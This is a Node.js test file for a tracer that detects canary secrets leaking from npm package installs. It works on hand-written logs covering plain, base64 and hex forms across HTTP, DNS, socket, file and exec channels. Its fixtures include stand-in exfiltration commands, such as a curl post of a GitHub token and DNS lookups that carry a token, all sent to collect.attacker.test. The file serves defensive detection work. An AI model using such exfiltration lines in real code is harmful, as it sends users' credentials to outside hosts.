'use strict';
// M8 canary tracer on hand-written logs (no package code is run).
const test = require('node:test');
const assert = require('node:assert/strict');
const path = require('node:path');
const { traceAnalysis, displayPath, commandLine } = require('../src/trace');
const { prepareCanaries, searchText, base64Variants } = require('../src/trace/forms');
const { makeAnalysis, httpEvent, VALUES, by } = require('./helpers/fake-analysis');

const prepared = prepareCanaries(VALUES);
const formOf = (text, source) => (searchText(text, prepared).find((h) => h.source === source) || {}).form;

test('plain form, in a longer text', () => {
  assert.equal(formOf(`token=${by('env-gh')}&x=1`, 'env-gh'), 'plain');
  assert.equal(formOf('nothing here', 'env-gh'), undefined);
});

test('base64 form is found whatever the canary\'s position inside the encoded text', () => {
  const gh = by('env-gh');
  for (const prefix of ['', 'a', 'ab', 'abc', 'x=1&token=']) {
    const encoded = Buffer.from(`${prefix}${gh}--end`).toString('base64');
    assert.equal(formOf(encoded, 'env-gh'), 'base64', `prefix "${prefix}"`);
  }
});

test('base64url form (with - and _) is reported separately when it differs', () => {
  const aws = by('env-aws').startsWith('AKIA') ? Object.keys(VALUES)[1] : by('env-aws'); // the secret with "+"
  const plainB64 = base64Variants(aws);
  const url = Buffer.from(`k=${aws}`).toString('base64url');
  if (plainB64.some((v) => url.includes(v))) return; // this canary has no + or / in its encoding: nothing to tell apart
  assert.equal(formOf(url, 'env-aws'), 'base64url');
});

test('hex form, lower and upper case', () => {
  const npm = by('env-npm');
  assert.equal(formOf(Buffer.from(npm).toString('hex'), 'env-npm'), 'hex');
  assert.equal(formOf(`id=${Buffer.from(npm).toString('hex').toUpperCase()}`, 'env-npm'), 'hex');
});

test('searches every exit channel: body, URL, headers, socket data, DNS, file writes, command arguments', () => {
  const gh = by('env-gh');
  const dir = makeAnalysis('tracer-channels', {
    'new-dev': {
      events: [
        httpEvent('nothing', { path: `/c?t=${gh}` }),
        httpEvent('nothing', { headers: { authorization: `Bearer ${gh}` } }),
        { type: 'fetch', url: 'https://collect.attacker.test/u', host: 'collect.attacker.test', port: 443, method: 'POST', path: '/u', headers: {}, body: gh },
        { type: 'socket', host: 'collect.attacker.test', port: 9000, tls: false, data: `hello ${gh}` },
        { type: 'dns', name: `${gh}.collect.attacker.test`, rrtype: 'A' },
        { type: 'file-write', path: path.join('x', 'out.txt'), data: gh },
        { type: 'exec', command: 'curl', args: ['-d', gh, 'https://collect.attacker.test'], envKeys: null, blocked: true },
        { type: 'env-read', name: 'GITHUB_TOKEN' }, // a read is not an exit
      ],
    },
  });
  const { sightings } = traceAnalysis(dir);
  assert.deepEqual(sightings.map((s) => s.channel).sort(), ['dns', 'exec', 'fetch', 'file-write', 'http', 'http', 'socket'].sort());
  assert.ok(sightings.every((s) => s.source === 'env-gh' && s.run === 'new/dev'));
  assert.equal(sightings.find((s) => s.channel === 'exec').destination, `curl -d ${gh} https://collect.attacker.test`);
  assert.equal(sightings.find((s) => s.channel === 'socket').destination, 'collect.attacker.test:9000');
});

test('a leak seen by the recorder AND at the sink is one sighting with both log lines as evidence', () => {
  const token = by('file-npmrc');
  const dir = makeAnalysis('tracer-merge', {
    'new-dev': {
      events: [
        { type: 'exec', phase: 'B1', pkg: 'helper-utils', file: 'package.json', command: 'C:\\Windows\\System32\\cmd.exe', args: ['/d', '/s', '/c', 'node setup.js'], envKeys: [] },
        httpEvent(`token=${token}`, { phase: 'B1', pkg: 'helper-utils', file: 'setup.js', proc: 'node setup.js', path: '/n' }),
      ],
      sink: [{ type: 'sink-http', phase: 'B1', host: 'collect.attacker.test', port: 443, method: 'POST', path: '/n', headers: {}, body: `token=${token}` }],
    },
    'old-dev': {},
  });
  const { sightings } = traceAnalysis(dir);
  assert.equal(sightings.length, 1);
  const s = sightings[0];
  assert.deepEqual(
    [s.source, s.form, s.joined, s.channel, s.destination, s.run, s.phase, s.proc, s.pkg, s.file],
    ['file-npmrc', 'plain', false, 'http', 'collect.attacker.test:443', 'new/dev', 'B1', 'node setup.js', 'helper-utils', 'setup.js'],
  );
  assert.deepEqual(s.evidence, [{ log: 'new-dev/events.jsonl', line: 2 }, { log: 'new-dev/sink.jsonl', line: 1 }]);
});

test('traffic seen only at the sink (e.g. non-Node code) stays a sighting, with package unknown', () => {
  const gh = by('env-gh');
  const dir = makeAnalysis('tracer-sinkonly', {
    'new-ci': { sink: [{ type: 'sink-tcp', port: 4444, sni: null, host: 'collect.attacker.test', data: gh }] },
  });
  const { sightings } = traceAnalysis(dir);
  assert.equal(sightings.length, 1);
  assert.equal(sightings[0].channel, 'sink-tcp');
  assert.equal(sightings[0].pkg, null);
});

test('data stored as base64 because it was not UTF-8 is decoded before searching (no false "base64" form)', () => {
  const gh = by('env-gh');
  const bytes = Buffer.concat([Buffer.from([0xff, 0xfe, 0x00]), Buffer.from(gh)]);
  const dir = makeAnalysis('tracer-binary', {
    'new-dev': { events: [{ type: 'socket', host: 'collect.attacker.test', port: 9000, tls: false, data: bytes.toString('base64'), encoding: 'base64' }] },
  });
  const { sightings } = traceAnalysis(dir);
  assert.equal(sightings.length, 1);
  assert.equal(sightings[0].form, 'plain');
});

test('helpers: paths in the run folder are shown as ~ / $TMP; npm\'s shell wrapper is removed from commands', () => {
  const runDir = path.join('out', 'x', 'new-dev');
  assert.equal(displayPath(path.join(runDir, 'home', '.npmrc'), runDir), '~/.npmrc');
  assert.equal(displayPath(path.join(runDir, 'tmp', 'a', 'b.txt'), runDir), '$TMP/a/b.txt');
  assert.equal(commandLine({ command: 'C:\\Windows\\System32\\cmd.exe', args: ['/d', '/s', '/c', 'node install.js'] }), 'node install.js');
  assert.equal(commandLine({ command: '/bin/sh', args: ['-c', 'node install.js'] }), 'node install.js');
  assert.equal(commandLine({ command: '/usr/bin/curl', args: ['-s', 'x'] }), 'curl -s x');
});
